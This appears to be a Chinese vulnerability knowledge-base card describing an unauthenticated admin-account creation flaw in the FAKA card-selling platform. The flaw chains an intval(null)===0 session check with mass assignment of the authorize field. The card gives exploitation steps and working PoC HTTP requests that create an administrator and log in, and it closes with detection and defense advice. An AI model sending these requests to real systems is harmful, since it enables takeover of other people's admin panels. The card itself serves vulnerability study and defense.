---
id: web-generic-auth-faka-index-info-unauth-user-add-authorize-admin
title: FAKA 后台未授权添加管理员：/admin/index/info 的 intval(id)===intval(session(user.id)) 未登录退化为 0===0，_form 自动存库且 authorize 权限字段可自带
type: scenario
domain: web
path: web/generic/auth
technique: faka-admin-info-intval-null-unauth-user-create-authorize
tags:
- php
- thinkphp
- auth-bypass
- authorization
- mass-assignment
- user-creation
- privilege-escalation
- faka
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V866
  verified_at: '2026-11-16T16:35:14+08:00'
  notes: 已对照原文(9953)与61张图片核对：Index::info 的 intval(request id)===intval(session user.id) 未登录 0===0、_form 批量入库、_form_filter 只合并 authorize 与查重、authorize=3 对应 admin 权限组、POST 添加 hhbb 成功并登录获得完整菜单，均与截图一致；pass() 需旧口令不可利用亦一致；dedup 与 ThinkPHP admin _initialize、BossCMS header-no-exit、EyouCMS get_token 卡均不同链。已将案例版本由 2.3.0 修正为 2.3.8（后台页脚）。原文未给受影响版本区间，未设 affected_versions。
url: /docs/web/generic/auth/web-generic-auth-faka-index-info-unauth-user-add-authorize-admin/
draft: false
kb_aliases:
- FAKA 未授权添加管理员
- 发卡平台后台未授权
- intval(session) 0 比较绕过
- authorize=3 权限提升
- _form 自动存库
- SystemUser 添加用户
---

## 一句话结论

FAKA 发卡平台后台 `Index::info()` 的访问判断是 `intval($this->request->request('id')) === intval(session('user.id'))`。未登录时 `session('user.id')` 为 null，`intval(null)` 为 0；请求不带 id 或带 `id=0` 时左边也是 0，等式成立，攻击者无需登录即可打开添加用户表单并提交。表单经 `_form()` 把整份 POST 自动入库，`_form_filter` 只检查用户名重复、不限制字段，攻击者自带 `authorize=3`（管理员权限组 ID）即可创建高权限账号并直接登录后台。

## 原理

- **判断条件在未登录时退化为 0===0**：`info()` 源码为
  `if (intval($this->request->request('id')) === intval(session('user.id'))) { return $this->_form('SystemUser', 'user/form'); }`。
  未登录时 `session('user.id')` 不存在，取值为 null → `intval(null) = 0`；`request('id')` 未传时为 null → 0，传 `id=0` 时也是 0。等价判断变成 `0 === 0`，鉴权形同虚设。这是「把可能为 null 的会话值与请求值同时 intval 后比较」的典型缺陷。
- **_form 自动绑定入库**：`_form($dbQuery, $tplFile, ...)` 在 POST 请求下取 `$data = array_merge($this->request->post(), $extendData)`，回调 `_form_filter` 后调用 `DataService::save($db, $data, $pk, $where)`。控制器没有字段白名单，POST 里出现的任何 `SystemUser` 表字段都会被写入（批量赋值）。
- **authorize 是权限组 ID**：`_form_filter` 只做两件事：`authorize` 若是数组用 `join(',')` 合并；未带 id 时检查 `username` 是否已存在。它没有剔除 `authorize`、`status` 等敏感字段。`authorize` 对应 `SystemAuth` 权限组，案例中超级管理员 admin 的值为 3；攻击者提交 `authorize=3` 即可让新用户继承管理员权限。
- **pass() 看似也有未授权入口但不可用**：同控制器 `pass()` 同样能未登录访问，但它要求提交 `oldpassword` 且与数据库中的 md5 相等，缺少旧口令时无法利用；有价值的只是 `info()` 的添加用户功能。
- **利用后直接登录**：新用户由 `SystemUser` 表单写入（密码由 `_form` 统一做 md5），用 `username/password` 登录 `/admin/login.html`，即可看到与 admin 相同的后台菜单（案例验证登录后功能完整）。

## 触发条件

- 目标为 FAKA 发卡平台（案例版本 2.3.8，ThinkPHP 5 系），存在 `admin/Index::info` 等这类用 `intval(...) === intval(session('user.id'))` 做归属判断的后台方法。
- 该后台 action 没有被独立登录中间件拦截（案例中未登录即可访问表单并提交）。
- 攻击者能访问 `/admin/index/info`，且 `SystemUser` 表允许插入用户。
- 登录接口可用（案例后台 `/admin/login.html` 带验证码，但正常获取验证码即可）。

## 利用步骤

1. 直接访问 `GET /admin/index/info`（不带 Cookie 或带任意未登录会话），若能返回添加用户表单即说明判断被绕过；也可尝试 `?id=0`。
2. 构造 POST，提交新用户名、密码及 `authorize=3`（若表单是多选，用 `authorize[]=3`，`_form_filter` 会 join 成逗号串）。
3. 收到「恭喜，数据保存成功！」后，用新账号登录后台；若能进入完整管理菜单，说明权限组已生效。
4. 若用户名已存在会报重复（`Duplicate entry` / 用户账号已经存在），换用户名即可。

## PoC

```http
GET /admin/index/info HTTP/1.1
Host: target
```

```http
POST /admin/index/info HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username=hhbb&phone=13680338899&mail=327378947%40qq.com&password=123456&desc=zzzzzzzzz&authorize=3
```

响应：`恭喜，数据保存成功!`；随后：

```http
POST /admin/login.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username=hhbb&password=123456&captcha=<验证码>
```

```php
// 漏洞判断（Index::info）核心
if (intval($this->request->request('id')) === intval(session('user.id'))) {
    return $this->_form('SystemUser', 'user/form');
}
```

```php
// User::_form_filter 只处理 authorize 合并与用户名重复，不限制字段
if (isset($data['authorize']) && is_array($data['authorize'])) {
    $data['authorize'] = join(',', $data['authorize']);
}
```

## 变体与关联

- 变体：`authorize[]=1&authorize[]=3` 或多权限组逗号串可组合多组权限；`status=1` 等字段同样可自带。
- 变体：只要后台 action 用「请求 id 与会话 id 双 intval 比较」，未登录时都可能退化为 `0===0`（如编辑个人资料、改密类方法），可批量审计同类控制器。
- 关联：[[web-generic-auth-eis-userinfo-asmx-unauth-user-create]] 是未授权用户创建的另一种入口；本卡的核心是 ThinkPHP `_form` 自动绑定 + `authorize` 权限字段可控。
- 关联：同文章中的上传绕过见 [[web-generic-file-upload-faka-md5-path-buildsavename-php-image-shell]]；两者分别对应后台入口与后台功能点。
- 边界：若目标在 `info` 前统一做了登录校验、`session('user.id')` 在未登录时返回非 0 值、或 `_form_filter`/`DataService::save` 明确白名单字段，则链失效。`pass()` 因需要旧口令不提供可利用性。

## 检测与防御

- 检测：未登录上下文请求 `/admin/index/info` 或其它后台 action 返回表单/成功提示；POST 中出现 `authorize`、`status`、`id=0` 等字段；新建用户后立刻登录；后台日志中同一 IP 完成「添加用户 → 新用户登录」。
- 防御：后台 action 统一做登录与权限中间件校验，不依赖业务方法内的 id 比较；比较前显式判断会话值存在且非空（如 `$uid = session('user.id'); if (!$uid || (int)$uid !== (int)$request->request('id'))`）；`_form`/`DataService::save` 增加字段白名单，`authorize`、`status`、`password` 等敏感字段只允许管理员在受控流程中修改；新用户默认最小权限，禁止客户端指定权限组。
